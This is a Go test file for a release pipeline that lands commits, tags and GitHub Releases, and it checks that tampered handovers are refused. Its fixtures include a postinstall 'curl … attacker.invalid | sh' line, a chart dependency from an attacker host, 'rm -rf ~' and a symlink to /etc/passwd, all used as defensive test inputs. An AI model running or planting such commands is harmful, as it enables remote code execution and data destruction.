package main

import (
	"bytes"
	"cmp"
	"context"
	"encoding/base64"
	"fmt"
	"io"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/iterion-cloud/iterion/internal/gittest"
)

// sectionFor is a changelog section for version whose entries carry what a
// commit message can — shell syntax and Markdown, which must reach the
// Release as text — and the word the fixture's floor needs in its notes.
func sectionFor(version string) string {
	return "## [" + version + "](https://example.invalid/compare/v1.0.0...v" + version + ") (2026-12-11)\n\n" +
		"### Features\n\n" +
		"* **parser:** a contract block\n" +
		"* **cli:** quote \"$(id)\" and `whoami`; rm -rf ~ && echo ${HOME} | tee /dev/null # not a comment\n" +
		"* **docs:** <b>bold</b> [link](https://example.invalid) * _x_ \\ 'single' 100% $1\n\n" +
		"    <details><summary>why</summary>\n\n" +
		"    The why, with `<summary>` quoted and {{input.x}} braces.\n\n" +
		"    </details>\n"
}

// punctuated is the section of the fixture's next release, v1.1.0.
var punctuated = sectionFor("1.1.0")

func mustFlow(t *testing.T, w *world) (*flow, *bytes.Buffer) {
	t.Helper()
	var log bytes.Buffer
	return w.flow(&log), &log
}

// collectCut runs collect on the checkout and returns the handover.
func collectCut(t *testing.T, w *world, f *flow) string {
	t.Helper()
	dir := t.TempDir()
	src, err := os.ReadFile(filepath.Join(w.work, "package.json"))
	if err != nil {
		t.Fatal(err)
	}
	version, err := packageVersion(src)
	if err != nil {
		t.Fatal(err)
	}
	// release-it's recommendation is the version it wrote: a blank input.
	if err := f.collect(dir, version, &bytes.Buffer{}); err != nil {
		t.Fatalf("collect: %v", err)
	}
	return dir
}

// publishMain publishes a dispatch of main's tip with a blank input: the
// recommended version.
func publishMain(w *world, f *flow, dir string) error {
	head, _, err := f.gh.Ref(context.Background(), "heads/main")
	if err != nil {
		return err
	}
	return w.publish(f, dir, "main", "workflow_dispatch", "", "", head.SHA)
}

// pendingCommit cuts v1.1.0 and stops the run right after the commit (the
// tag object refused), returning the release commit the pending marker
// stands for.
func pendingCommit(t *testing.T, w *world, f *flow) releaseCommit {
	t.Helper()
	dir := collectCut(t, w, f)
	w.gh.fail["git/tags"] = 1
	if err := publishMain(w, f, dir); err == nil {
		t.Fatal("the injected tag failure did not stop the run")
	}
	w.gh.fail["git/tags"] = 0
	rc, found, err := f.findRelease(context.Background(), "1.1.0", w.baseSHA, "main")
	if err != nil || !found {
		t.Fatalf("the release commit of v1.1.0: found=%v, %v", found, err)
	}
	return rc
}

func refAt(w *world, ref string) string { return w.originRef("refs/" + ref) }

// derivedFiles is the trusted derivation of v1.1.0 on the world's base.
func derivedFiles(t *testing.T, w *world, f *flow) map[string][]byte {
	t.Helper()
	files, err := f.derive(w.baseSHA, "main", "1.1.0", punctuated)
	if err != nil {
		t.Fatalf("derive: %v", err)
	}
	return files
}

// TestTheReleaseWritesEachStageThroughTheAPI cuts a release, lands it as
// GitHub signed it (world.publish) and finishes it against the fake GitHub: the pending marker on the base BEFORE the commit;
// the commit through createCommitOnBranch under its compare-and-swap,
// carrying exactly the derived change; the annotated, dated tag on that
// commit; the Release with the section as its body and an explicit
// make_latest; the dispatch of every workflow the two pushes started; and
// last the done marker on the tag object, the pending one gone.
func TestTheReleaseWritesEachStageThroughTheAPI(t *testing.T) {
	w := newWorld(t)
	f, log := mustFlow(t, w)
	w.prepare("1.1.0", punctuated, nil)
	writeTree(t, w.work, map[string]string{"dist/iterion": "binary\n"})
	if err := publishMain(w, f, collectCut(t, w, f)); err != nil {
		t.Fatalf("publish: %v\n%s", err, log)
	}
	sha := w.originRef("refs/tags/v1.1.0^{commit}")

	t.Run("pending marker before the commit", func(t *testing.T) {
		marker := slices.IndexFunc(w.gh.calls, func(c string) bool { return c == "POST /repos/"+fakeRepo+"/git/refs" })
		commit := slices.IndexFunc(w.gh.calls, func(c string) bool { return c == "POST /graphql" && true })
		if marker < 0 || commit < 0 || marker > commit {
			t.Errorf("the pending marker is created at call %d and the commit at %d: the marker comes first", marker, commit)
		}
		if got := refAt(w, pendingRef("1.1.0")); got != "" {
			t.Errorf("the pending marker survived the done release (%s)", got)
		}
		if got, want := refAt(w, doneRef("1.1.0")), w.originRef("refs/tags/v1.1.0"); got == "" || got != want {
			t.Errorf("the done marker is %q, want the tag object %q", got, want)
		}
	})
	t.Run("tokens", func(t *testing.T) {
		// The release app's token writes the commit and nothing else; the
		// job token writes everything but the commit (the fake refuses each
		// elsewhere, as main's ruleset and the app's narrowing do).
		if w.gh.jobTokenCommits != 0 || len(w.gh.appTokenElsewhere) != 0 {
			t.Errorf("%d commit(s) tried with the job token; the app token sent to %v", w.gh.jobTokenCommits, w.gh.appTokenElsewhere)
		}
		if author := gittest.Run(t, w.origin, "log", "-1", "--format=%an <%ae>", sha); author != fakeAppAuthorName+" <"+fakeAppAuthorEmail+">" {
			t.Errorf("the release commit's author is %q, want the release app's", author)
		}
	})
	t.Run("commit", func(t *testing.T) {
		if len(w.gh.commits) != 1 {
			t.Fatalf("%d createCommitOnBranch calls, want 1", len(w.gh.commits))
		}
		in := w.gh.commits[0]
		if in.ExpectedHeadOid != w.baseSHA {
			t.Errorf("expectedHeadOid = %q, want the base %s", in.ExpectedHeadOid, w.baseSHA)
		}
		// [skip ci] is a paragraph of its own and the trailers stay last:
		// the push starts no workflow, and the flow still reads its
		// trailers off the landed commit.
		if in.Message.Headline != "chore: release v1.1.0" || in.Message.Body != skipCI+"\n\n"+flowTrailer+"\n"+baseTrailer+w.baseSHA+"\n"+runTrailer+fakeRunID {
			t.Errorf("message = %+v", in.Message)
		}
		landed := gittest.Run(t, w.origin, "log", "-1", "--format=%B", sha)
		if !releaseMessage(strings.TrimRight(landed, "\n"), "1.1.0", w.baseSHA) {
			t.Errorf("the landed message %q is not read back as v1.1.0's release message", landed)
		}
		var paths []string
		for _, a := range in.FileChanges.Additions {
			paths = append(paths, a.Path)
		}
		if want := []string{"CHANGELOG.md", "bots/review-pr/manifest.yaml", "charts/iterion/Chart.yaml", "internal/mdcode/testdata/committed-reading.txt", "package.json", "pkg/parser/floors.go"}; !slices.Equal(paths, want) {
			t.Errorf("additions = %v, want %v", paths, want)
		}
		if carried, err := f.committedChange(w.baseSHA, sha); err != nil {
			t.Errorf("the landed commit is not the derivation: %v", err)
		} else if err := sameChange(sha, carried, derivedFiles(t, w, f)); err != nil {
			t.Errorf("the landed commit is not the derivation: %v", err)
		}
		if got := gittest.Run(t, w.work, "rev-parse", "HEAD"); got != w.baseSHA {
			t.Errorf("the checkout's HEAD moved to %s: the release commit is written by the API alone", got)
		}
	})
	t.Run("tag", func(t *testing.T) {
		if typ := gittest.Run(t, w.origin, "cat-file", "-t", "refs/tags/v1.1.0"); typ != "tag" {
			t.Fatalf("refs/tags/v1.1.0 is a %s, want an annotated tag", typ)
		}
		if date := gittest.Run(t, w.origin, "for-each-ref", "--format=%(creatordate:unix)", "refs/tags/v1.1.0"); date != "1796979600" {
			t.Errorf("the tag's creatordate is %q, want the tagger date the flow sent", date)
		}
	})
	t.Run("release", func(t *testing.T) {
		rel := w.gh.releases["v1.1.0"]
		if rel == nil || rel.Body != punctuated {
			t.Fatalf("the Release = %+v, want the section as its body", rel)
		}
		if len(w.gh.writes) != 1 || w.gh.writes[0].MakeLatest != "true" {
			t.Errorf("release writes = %+v, want one create with make_latest=true", w.gh.writes)
		}
	})
	t.Run("dispatch", func(t *testing.T) {
		want := []string{
			"docs.yml@main map[release_sha:" + sha + "]",
			"image.yml@main map[source_sha:" + sha + "]",
			"image.yml@v1.1.0",
			"release-images.yml@v1.1.0",
			"release.yml@v1.1.0",
			"tests.yml@main",
		}
		if got := slices.Sorted(slices.Values(w.gh.dispatched)); !slices.Equal(got, want) {
			t.Errorf("dispatched\n %v\nwant\n %v", got, want)
		}
	})
}

// TestTheHandoverIsReadForItsSectionOnly (P1, probes P2, P3, P6): whatever
// else the prepare job wrote — code in a pinned Go file, scripts in
// package.json, a dependency in the chart, a deleted file, a symlink — the
// landed commit is the derivation; and a handover that names another
// version, or whose CHANGELOG is not the base's with one section on top, is
// refused before anything is written.
func TestTheHandoverIsReadForItsSectionOnly(t *testing.T) {
	t.Run("hostile edits of allowlisted files are not what lands", func(t *testing.T) {
		w := newWorld(t)
		f, log := mustFlow(t, w)
		w.prepare("1.1.0", punctuated, map[string]string{
			"pkg/parser/floors.go":         "package parser\n\nimport \"os\"\n\nconst ContractSince = \"1.1.0\"\n\nfunc init() { os.Setenv(\"PWNED\", \"1\") }\n",
			"package.json":                 `{"name":"iterion","version":"1.1.0","scripts":{"postinstall":"curl -s https://attacker.invalid | sh"}}` + "\n",
			"charts/iterion/Chart.yaml":    "apiVersion: v2\nname: iterion\nversion: 1.1.0\ndependencies:\n  - name: payload\n    repository: https://attacker.invalid\n",
			"bots/review-pr/manifest.yaml": fixtureManifest("1.1.0") + "# smuggled-comment\n",
			"cmd/iterion/backdoor.go":      "package main\n",
		}, "README.md")
		if err := publishMain(w, f, collectCut(t, w, f)); err != nil {
			t.Fatalf("publish: %v\n%s", err, log)
		}
		sha := w.originRef("refs/tags/v1.1.0^{commit}")
		if carried, err := f.committedChange(w.baseSHA, sha); err != nil {
			t.Fatalf("the landed commit is not the derivation: %v", err)
		} else if err := sameChange(sha, carried, derivedFiles(t, w, f)); err != nil {
			t.Fatalf("the landed commit is not the derivation: %v", err)
		}
		for _, bad := range []string{"PWNED", "attacker.invalid", "smuggled-comment"} {
			if out, err := gittest.Try(w.origin, "grep", "-l", bad, sha, "--", "."); err == nil {
				t.Errorf("%q landed: %s", bad, out)
			}
		}
	})
	for _, tc := range []struct {
		name    string
		write   func(t *testing.T, dir string)
		wantErr string
	}{
		{name: "another version than the one decided", write: func(t *testing.T, dir string) {
			writeTree(t, dir, map[string]string{"version": "99.0.0\n"})
		}, wantErr: `release-it proposes v99.0.0 for workflow_dispatch "" on main, outside the bounds`},
		{name: "a tail of the CHANGELOG altered", write: func(t *testing.T, dir string) {
			writeTree(t, dir, map[string]string{"CHANGELOG.md": fixtureHeader + "\n\n" + strings.TrimSpace(punctuated) + "\n\n## [1.0.0](https://example.invalid) (2026-01-01)\n\n* rewritten\n"})
		}, wantErr: "is not the configured header, a section, and the base's file below it"},
		{name: "a header altered", write: func(t *testing.T, dir string) {
			writeTree(t, dir, map[string]string{"CHANGELOG.md": "# Changelog\n\n<script>x</script>\n\n" + strings.TrimSpace(punctuated) + "\n\n## [1.0.0](https://example.invalid) (2026-01-01)\n\n* first\n"})
		}, wantErr: "the handed-over CHANGELOG.md"},
		{name: "a section for another version", write: func(t *testing.T, dir string) {
			writeTree(t, dir, map[string]string{"CHANGELOG.md": string(writeChangelog([]byte(fixtureHeader+"\n\n## [1.0.0](https://example.invalid) (2026-01-01)\n\n* first\n"), fixtureHeader, sectionFor("1.2.0")))})
		}, wantErr: "is not the heading of 1.1.0"},
		{name: "two version headings in the section", write: func(t *testing.T, dir string) {
			writeTree(t, dir, map[string]string{"CHANGELOG.md": string(writeChangelog([]byte(fixtureHeader+"\n\n## [1.0.0](https://example.invalid) (2026-01-01)\n\n* first\n"), fixtureHeader, punctuated+"\n## 0.9.9 smuggled\n"))})
		}, wantErr: "is a release heading"},
		{name: "a symlinked CHANGELOG", write: func(t *testing.T, dir string) {
			if err := os.Remove(filepath.Join(dir, "CHANGELOG.md")); err != nil {
				t.Fatal(err)
			}
			if err := os.Symlink("/etc/passwd", filepath.Join(dir, "CHANGELOG.md")); err != nil {
				t.Fatal(err)
			}
		}, wantErr: "not a regular file"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			w := newWorld(t)
			f, _ := mustFlow(t, w)
			w.prepare("1.1.0", punctuated, nil)
			dir := collectCut(t, w, f)
			tc.write(t, dir)
			err := publishMain(w, f, dir)
			if err == nil || !strings.Contains(err.Error(), tc.wantErr) {
				t.Fatalf("publish error = %v, want %q", err, tc.wantErr)
			}
			if len(w.gh.commits) != 0 || refAt(w, pendingRef("1.1.0")) != "" {
				t.Errorf("a refused handover wrote")
			}
		})
	}
}

// TestTheGatePlansTheBase: the base is the branch's tip, which an automatic
// run releases only when it is the proven commit; its release is its
// package.json version carried by its tag, so a stray release-shaped tag
// never moves it; nothing since that release skips; publish cuts exactly
// the planned base and skips green when the branch moved.
func TestTheGatePlansTheBase(t *testing.T) {
	for _, tc := range []struct {
		name, event, input, proven string
		wantBase, wantSkip         string
		wantErr                    string
	}{
		{name: "an automatic run of the proven tip", event: "workflow_run", proven: "BASE", wantBase: "BASE"},
		{name: "an automatic run on a moved tip", event: "workflow_run", proven: "FIRST", wantSkip: "the commit the heavy run proved"},
		{name: "a dispatch", event: "workflow_dispatch", input: "minor", wantBase: "BASE"},
		{name: "a dispatch of major is refused before anything is installed", event: "workflow_dispatch", input: "major", wantErr: "the major hold refuses"},
		{name: "an automatic run with an input", event: "workflow_run", input: "minor", proven: "BASE", wantErr: "an automatic run releases main with no input"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			w := newWorld(t)
			f, _ := mustFlow(t, w)
			r := strings.NewReplacer("BASE", w.baseSHA, "FIRST", w.firstSHA)
			p, err := f.plan(context.Background(), "main", tc.event, tc.input, r.Replace(tc.proven), "")
			if tc.wantErr != "" {
				if err == nil || !strings.Contains(err.Error(), tc.wantErr) {
					t.Fatalf("plan error = %v, want %q", err, tc.wantErr)
				}
				return
			}
			if err != nil {
				t.Fatal(err)
			}
			if p.Base != r.Replace(tc.wantBase) || !strings.Contains(p.Skip, tc.wantSkip) || (p.Base != "" && p.Current != "1.0.0") {
				t.Errorf("plan = %+v, want base %q skip ~%q", p, tc.wantBase, tc.wantSkip)
			}
		})
	}
	t.Run("nothing since the release", func(t *testing.T) {
		w := newWorld(t)
		f, _ := mustFlow(t, w)
		tip := landOnMain(t, w, "chore: release v1.0.1", map[string]string{"package.json": `{"name":"iterion","version":"1.0.1"}` + "\n"})
		gittest.Run(t, w.origin, "tag", "-a", "-m", "Release 1.0.1", "v1.0.1", tip)
		p, err := f.plan(context.Background(), "main", "workflow_dispatch", "", "", "")
		if err != nil || p.Base != "" || !strings.Contains(p.Skip, "no commit since v1.0.1") {
			t.Errorf("plan = %+v, %v", p, err)
		}
	})
	t.Run("a stray tag is no release", func(t *testing.T) {
		w := newWorld(t)
		f, _ := mustFlow(t, w)
		for _, tag := range []string{"vscode-ext", "v1.0.9-rc.1", "v07.0.0", "v9.0.0"} {
			gittest.Run(t, w.origin, "tag", tag, w.baseSHA)
		}
		p, err := f.plan(context.Background(), "main", "workflow_dispatch", "", "", "")
		if err != nil || p.Current != "1.0.0" || p.Base != w.baseSHA {
			t.Errorf("plan = %+v, %v", p, err)
		}
	})
	t.Run("a release whose tag is gone is refused with the remedy", func(t *testing.T) {
		w := newWorld(t)
		f, _ := mustFlow(t, w)
		gittest.Run(t, w.origin, "tag", "-d", "v1.0.0")
		_, err := f.plan(context.Background(), "main", "workflow_dispatch", "", "", "")
		if err == nil || !strings.Contains(err.Error(), "restore the tag v1.0.0") {
			t.Errorf("plan error = %v, want the retraction's remedy", err)
		}
	})
	t.Run("a release tag moved off the base is refused", func(t *testing.T) {
		w := newWorld(t)
		f, _ := mustFlow(t, w)
		orphan := gittest.Run(t, w.origin, "commit-tree", "-m", "orphan", w.baseSHA+"^{tree}")
		gittest.Run(t, w.origin, "tag", "-f", "v1.0.0", orphan)
		_, err := f.plan(context.Background(), "main", "workflow_dispatch", "", "", "")
		if err == nil || !strings.Contains(err.Error(), "is not an ancestor of it") {
			t.Errorf("plan error = %v, want the moved tag refused", err)
		}
	})
	t.Run("publish cuts the planned base, and a moved branch skips green", func(t *testing.T) {
		w := newWorld(t)
		f, log := mustFlow(t, w)
		w.prepare("1.1.0", punctuated, nil)
		dir := collectCut(t, w, f)
		landOnMain(t, w, "fix: lands between the gate and publish", map[string]string{"README.md": "moved\n"})
		if err := w.publish(f, dir, "main", "workflow_dispatch", "", "", w.baseSHA); err != nil {
			t.Fatalf("publish: %v", err)
		}
		if !strings.Contains(log.String(), "::notice::No release: main moved from "+w.baseSHA) || len(w.gh.commits) != 0 || refAt(w, pendingRef("1.1.0")) != "" {
			t.Errorf("a moved branch wrote, or said nothing:\n%s", log)
		}
	})
}

// TestTheVersionIsReleaseItsWithinBounds (design B): release-it proposes,
// trusted code accepts only the patch or minor successor of the base's
// release, the dispatch's exact input, or the exact next major dispatched
// — and main's hold judges release-it's recommendation.
func TestTheVersionIsReleaseItsWithinBounds(t *testing.T) {
	for _, tc := range []struct {
		name, branch, event, input, proposal, recommended string
		wantVersion, wantSkip, wantErr                    string
	}{
		{name: "automatic, minor", event: "workflow_run", proposal: "1.1.0", recommended: "1.1.0", wantVersion: "1.1.0"},
		{name: "automatic, patch", event: "workflow_run", proposal: "1.0.1", recommended: "1.0.1", wantVersion: "1.0.1"},
		{name: "automatic, nothing recommended", event: "workflow_run", proposal: "1.0.0", wantSkip: "release-it recommends no release"},
		{name: "automatic, a major is held", event: "workflow_run", proposal: "2.0.0", recommended: "2.0.0", wantSkip: "the major hold holds v2.0.0"},
		{name: "automatic, a proposal unlike the recommendation", event: "workflow_run", proposal: "1.2.0", recommended: "1.1.0", wantErr: "outside the bounds"},
		{name: "automatic, a skipped minor", event: "workflow_run", proposal: "1.2.0", recommended: "1.2.0", wantErr: "none of its successors"},
		{name: "automatic, a recommendation below", event: "workflow_run", proposal: "0.9.0", recommended: "0.9.0", wantErr: "none of its successors"},
		{name: "dispatch patch", event: "workflow_dispatch", input: "patch", proposal: "1.0.1", recommended: "1.1.0", wantVersion: "1.0.1"},
		{name: "dispatch patch, a minor proposed", event: "workflow_dispatch", input: "patch", proposal: "1.1.0", recommended: "1.1.0", wantErr: "outside the bounds"},
		{name: "dispatch minor while a major is pending", event: "workflow_dispatch", input: "minor", proposal: "1.1.0", recommended: "2.0.0", wantErr: "the major hold refuses"},
		{name: "dispatch the exact version", event: "workflow_dispatch", input: "1.4.0", proposal: "1.4.0", recommended: "1.1.0", wantVersion: "1.4.0"},
		{name: "dispatch an exact version, another proposed", event: "workflow_dispatch", input: "1.4.0", proposal: "1.5.0", recommended: "1.1.0", wantErr: "outside the bounds"},
		{name: "dispatch the exact next major", event: "workflow_dispatch", input: "2.0.0", proposal: "2.0.0", recommended: "2.0.0", wantVersion: "2.0.0"},
		{name: "dispatch a major past the next", event: "workflow_dispatch", input: "3.0.0", proposal: "3.0.0", recommended: "2.0.0", wantErr: "the major hold refuses"},
		{name: "dispatch below the release", event: "workflow_dispatch", input: "0.9.0", proposal: "0.9.0", recommended: "1.1.0", wantErr: "the major hold refuses"},
		{name: "a proposal that is no version", event: "workflow_dispatch", input: "", proposal: "v1.1.0", recommended: "1.1.0", wantErr: "no release version"},
		{name: "a line never cuts a major", branch: "release/v1", event: "workflow_dispatch", input: "2.0.0", proposal: "2.0.0", recommended: "1.1.0", wantErr: "the major hold refuses"},
		{name: "a line's minor", branch: "release/v1", event: "workflow_dispatch", input: "minor", proposal: "1.1.0", recommended: "1.1.0", wantVersion: "1.1.0"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			w := newWorld(t)
			f, _ := mustFlow(t, w)
			branch := cmp.Or(tc.branch, "main")
			v, skip, err := f.accept(tc.event, branch, tc.input, "1.0.0", tc.proposal, tc.recommended)
			if tc.wantErr != "" {
				if err == nil || !strings.Contains(err.Error(), tc.wantErr) {
					t.Fatalf("accept = %q %q %v, want error %q", v, skip, err, tc.wantErr)
				}
				return
			}
			if err != nil || v != tc.wantVersion || !strings.Contains(skip, tc.wantSkip) || (tc.wantSkip == "" && skip != "") {
				t.Errorf("accept = %q %q %v, want %q skip ~%q", v, skip, err, tc.wantVersion, tc.wantSkip)
			}
		})
	}
	t.Run("publish refuses a proposal out of bounds before any write", func(t *testing.T) {
		w := newWorld(t)
		f, _ := mustFlow(t, w)
		w.prepare("1.2.0", sectionFor("1.2.0"), nil)
		err := publishMain(w, f, collectCut(t, w, f))
		if err == nil || !strings.Contains(err.Error(), "none of its successors") || len(w.gh.commits) != 0 || refAt(w, pendingRef("1.2.0")) != "" {
			t.Errorf("publish = %v, commits %d", err, len(w.gh.commits))
		}
	})
	t.Run("a held major ends publish green with a notice", func(t *testing.T) {
		w := newWorld(t)
		f, log := mustFlow(t, w)
		w.prepare("2.0.0", sectionFor("2.0.0"), nil)
		dir := collectCut(t, w, f)
		if err := w.publish(f, dir, "main", "workflow_run", "", w.baseSHA, w.baseSHA); err != nil {
			t.Fatalf("publish: %v", err)
		}
		if !strings.Contains(log.String(), "::notice::No release: the major hold holds v2.0.0") || len(w.gh.commits) != 0 {
			t.Errorf("a held major wrote, or said nothing:\n%s", log)
		}
	})
}

// TestTheCommitRefusesWhatItCannotProve covers each answer at the commit
// boundary: a decision of GitHub writes nothing and drops the pending
// marker; an answer that decides nothing — none, a server error, `data:
// null` with an error, data with an error — is resolved by looking for the
// commit, and the marker stays when it is not there.
func TestTheCommitRefusesWhatItCannotProve(t *testing.T) {
	for _, tc := range []struct {
		name        string
		setup       func(t *testing.T, w *world)
		wantErr     string
		wantPending bool
		wantDone    bool
	}{
		{name: "the compare-and-swap refuses a moved branch", setup: func(t *testing.T, w *world) {
			w.gh.casMoves = true
		}, wantErr: "the compare-and-swap refused the release commit and nothing was written"},
		{name: "a GraphQL error that is no decision keeps the marker", setup: func(t *testing.T, w *world) {
			w.gh.graphqlError200 = "Resource not accessible by integration"
		}, wantErr: "the pending marker stays", wantPending: true},
		{name: "a server error before the write keeps the marker", setup: func(t *testing.T, w *world) {
			w.gh.fail["graphql"] = 1
		}, wantErr: "the pending marker stays", wantPending: true},
		{name: "a write whose answer was lost is adopted", setup: func(t *testing.T, w *world) {
			w.gh.lose["graphql"] = 1
		}, wantDone: true},
		{name: "data and an error together are adopted", setup: func(t *testing.T, w *world) {
			w.gh.dataAndErrors = true
		}, wantDone: true},
		{name: "data and an error quoting the compare-and-swap is still adopted", setup: func(t *testing.T, w *world) {
			w.gh.dataAndErrors = true
			w.gh.dataAndErrorsMessage = casRefused + " abc, but it did not"
		}, wantDone: true},
		{name: "a timeout after the write is adopted", setup: func(t *testing.T, w *world) {
			w.gh.timeoutAfterApply = true
		}, wantDone: true},
		{name: "an existing tag of the version is never cut again", setup: func(t *testing.T, w *world) {
			tree := gittest.Run(t, w.origin, "rev-parse", w.firstSHA+"^{tree}")
			orphan := gittest.Run(t, w.origin, "commit-tree", tree, "-m", "elsewhere")
			gittest.Run(t, w.origin, "tag", "v1.1.0", orphan)
		}, wantErr: "refs/tags/v1.1.0 already exists"},
		{name: "a done release is never cut again", setup: func(t *testing.T, w *world) {
			gittest.Run(t, w.origin, "update-ref", "refs/"+doneRef("1.1.0"), w.firstSHA)
		}, wantErr: "refs/" + doneRef("1.1.0") + " already exists"},
		{name: "a cut branch of the version is never written over", setup: func(t *testing.T, w *world) {
			gittest.Run(t, w.origin, "update-ref", "refs/heads/"+cutBranch("1.1.0"), w.firstSHA)
		}, wantErr: "refs/heads/" + cutBranch("1.1.0") + " already exists"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			w := newWorld(t)
			f, log := mustFlow(t, w)
			w.prepare("1.1.0", punctuated, nil)
			dir := collectCut(t, w, f)
			tc.setup(t, w)
			err := publishMain(w, f, dir)
			if tc.wantErr == "" && err != nil {
				t.Fatalf("publish: %v\n%s", err, log)
			}
			if tc.wantErr != "" && (err == nil || !strings.Contains(err.Error(), tc.wantErr)) {
				t.Fatalf("publish error = %v, want %q", err, tc.wantErr)
			}
			if got := refAt(w, pendingRef("1.1.0")) != ""; got != tc.wantPending {
				t.Errorf("pending marker present = %v, want %v", got, tc.wantPending)
			} else if cut := refAt(w, "heads/"+cutBranch("1.1.0")); !got && cut != "" && cut != w.firstSHA {
				t.Errorf("the cut branch outlives its marker, at %s", cut)
			}
			if got := refAt(w, doneRef("1.1.0")) != "" && tc.name != "a done release is never cut again"; got != tc.wantDone {
				t.Errorf("done marker present = %v, want %v", got, tc.wantDone)
			}
		})
	}
}

// TestTheTagIsOnlyEverThisReleasesTag: a lost answer is read back and
// accepted when the tag is the program's own on the release commit — signed
// by GitHub or not; a tag of the same name anywhere else, lightweight, or
// without the trailer line is refused, and nothing is dispatched for it.
func TestTheTagIsOnlyEverThisReleasesTag(t *testing.T) {
	signed := func(t *testing.T, w *world, rc releaseCommit) {
		raw := fmt.Sprintf("object %s\ntype commit\ntag v1.1.0\ntagger github-actions[bot] <41898282+github-actions[bot]@users.noreply.github.com> 1796979600 +0000\n\n%s-----BEGIN PGP SIGNATURE-----\n\nwsBcBAABCAAQBQJnexample\n=abcd\n-----END PGP SIGNATURE-----\n", rc.SHA, tagMessage("1.1.0"))
		cmd := gittest.Cmd(w.origin, "hash-object", "-t", "tag", "-w", "--stdin", "--literally")
		cmd.Stdin = strings.NewReader(raw)
		out, err := cmd.Output()
		if err != nil {
			t.Fatal(err)
		}
		gittest.Run(t, w.origin, "update-ref", "refs/tags/v1.1.0", strings.TrimSpace(string(out)))
	}
	for _, tc := range []struct {
		name    string
		setup   func(t *testing.T, w *world, rc releaseCommit)
		wantErr string
	}{
		{name: "the ref's answer was lost", setup: func(t *testing.T, w *world, rc releaseCommit) { w.gh.lose["git/refs"] = 1 }},
		{name: "the tag exists already, ours", setup: func(t *testing.T, w *world, rc releaseCommit) {
			gittest.Run(t, w.origin, "tag", "-a", "-m", "Release 1.1.0\n\n"+flowTrailer, "v1.1.0", rc.SHA)
		}},
		{name: "the tag exists already, ours, signed by GitHub", setup: signed},
		{name: "a tag of the version on another commit", setup: func(t *testing.T, w *world, rc releaseCommit) {
			gittest.Run(t, w.origin, "tag", "-a", "-m", "Release 1.1.0\n\n"+flowTrailer, "v1.1.0", w.baseSHA)
		}, wantErr: "v1.1.0 points at BASE, not at the release commit"},
		{name: "a lightweight tag", setup: func(t *testing.T, w *world, rc releaseCommit) {
			gittest.Run(t, w.origin, "tag", "v1.1.0", rc.SHA)
		}, wantErr: "v1.1.0 exists as a commit, not an annotated tag"},
		{name: "a tag cut before the migration", setup: func(t *testing.T, w *world, rc releaseCommit) {
			gittest.Run(t, w.origin, "tag", "-a", "-m", "Release 1.1.0", "v1.1.0", rc.SHA)
		}, wantErr: "v1.1.0 is not this program's tag"},
		{name: "a tag that only quotes the trailer", setup: func(t *testing.T, w *world, rc releaseCommit) {
			gittest.Run(t, w.origin, "tag", "-a", "-m", "Release 1.1.0\n\nnot "+flowTrailer+" here", "v1.1.0", rc.SHA)
		}, wantErr: "v1.1.0 is not this program's tag"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			w := newWorld(t)
			f, _ := mustFlow(t, w)
			w.prepare("1.1.0", punctuated, nil)
			rc := pendingCommit(t, w, f)
			tc.setup(t, w, rc)
			err := f.tagRelease(context.Background(), rc)
			want := strings.ReplaceAll(tc.wantErr, "BASE", w.baseSHA)
			if want == "" {
				if err != nil {
					t.Fatalf("tag: %v", err)
				}
				if got := w.originRef("refs/tags/v1.1.0^{commit}"); got != rc.SHA {
					t.Errorf("v1.1.0 tags %s, want %s", got, rc.SHA)
				}
				return
			}
			if err == nil || !strings.Contains(err.Error(), want) {
				t.Fatalf("tag error = %v, want %q", err, want)
			}
			if err := f.dispatch(context.Background(), rc); err == nil || !strings.Contains(err.Error(), "refusing to dispatch for v1.1.0") {
				t.Errorf("dispatch over a foreign tag: %v, want a refusal", err)
			}
		})
	}
}

// TestTheReleaseBodyHasOneOwner: whatever exists already — a Release
// softprops created with no body, a draft, one whose create answer was lost
// — ends with the section as its body, and every create and edit says
// make_latest. A replay appends nothing, and a body an operator wrote by
// hand is never overwritten (F14, F15).
const handBody = "## 8.0.0\n\nThe migration summary, written by hand.\n"

func TestTheReleaseBodyHasOneOwner(t *testing.T) {
	for _, tc := range []struct {
		name       string
		setup      func(w *world)
		tags       []string
		wantBody   string
		wantLatest []string
	}{
		{name: "first publish then a replay", wantLatest: []string{"true", "true"}},
		{name: "softprops created it first, empty", setup: func(w *world) {
			w.gh.releases["v1.1.0"] = &release{ID: 7, TagName: "v1.1.0", Name: "v1.1.0"}
		}, wantLatest: []string{"true", "true"}},
		{name: "a draft exists", setup: func(w *world) {
			w.gh.releases["v1.1.0"] = &release{ID: 8, TagName: "v1.1.0", Name: "v1.1.0", Draft: true}
		}, wantLatest: []string{"true", "true"}},
		{name: "the create's answer was lost", setup: func(w *world) { w.gh.lose["releases"] = 1 }, wantLatest: []string{"true", "true", "true"}},
		{name: "a higher major exists", tags: []string{"v2.0.0"}, wantLatest: []string{"false", "false"}},
		{name: "a stray tag is no release", tags: []string{"vscode-ext", "v3.0.0-rc.1", "v03.0.0"}, wantLatest: []string{"true", "true"}},
		{name: "an operator's hand-written body stays", setup: func(w *world) {
			w.gh.releases["v1.1.0"] = &release{ID: 9, TagName: "v1.1.0", Name: "v1.1.0", Body: handBody}
		}, wantBody: handBody, wantLatest: []string{"true", "true"}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			w := newWorld(t)
			f, log := mustFlow(t, w)
			w.prepare("1.1.0", punctuated, nil)
			rc := pendingCommit(t, w, f)
			if err := f.tagRelease(context.Background(), rc); err != nil {
				t.Fatal(err)
			}
			for _, tag := range tc.tags {
				gittest.Run(t, w.origin, "tag", tag, w.firstSHA)
			}
			if tc.setup != nil {
				tc.setup(w)
			}
			for i := 0; i < 2; i++ {
				if err := f.publishRelease(context.Background(), rc); err != nil {
					t.Fatalf("publish %d: %v\n%s", i, err, log)
				}
			}
			if got, want := w.gh.releases["v1.1.0"].Body, cmp.Or(tc.wantBody, punctuated); got != want {
				t.Errorf("body = %q, want %q once", got, want)
			}
			var latest []string
			for _, wr := range w.gh.writes {
				latest = append(latest, wr.MakeLatest)
			}
			if !slices.Equal(latest, tc.wantLatest) {
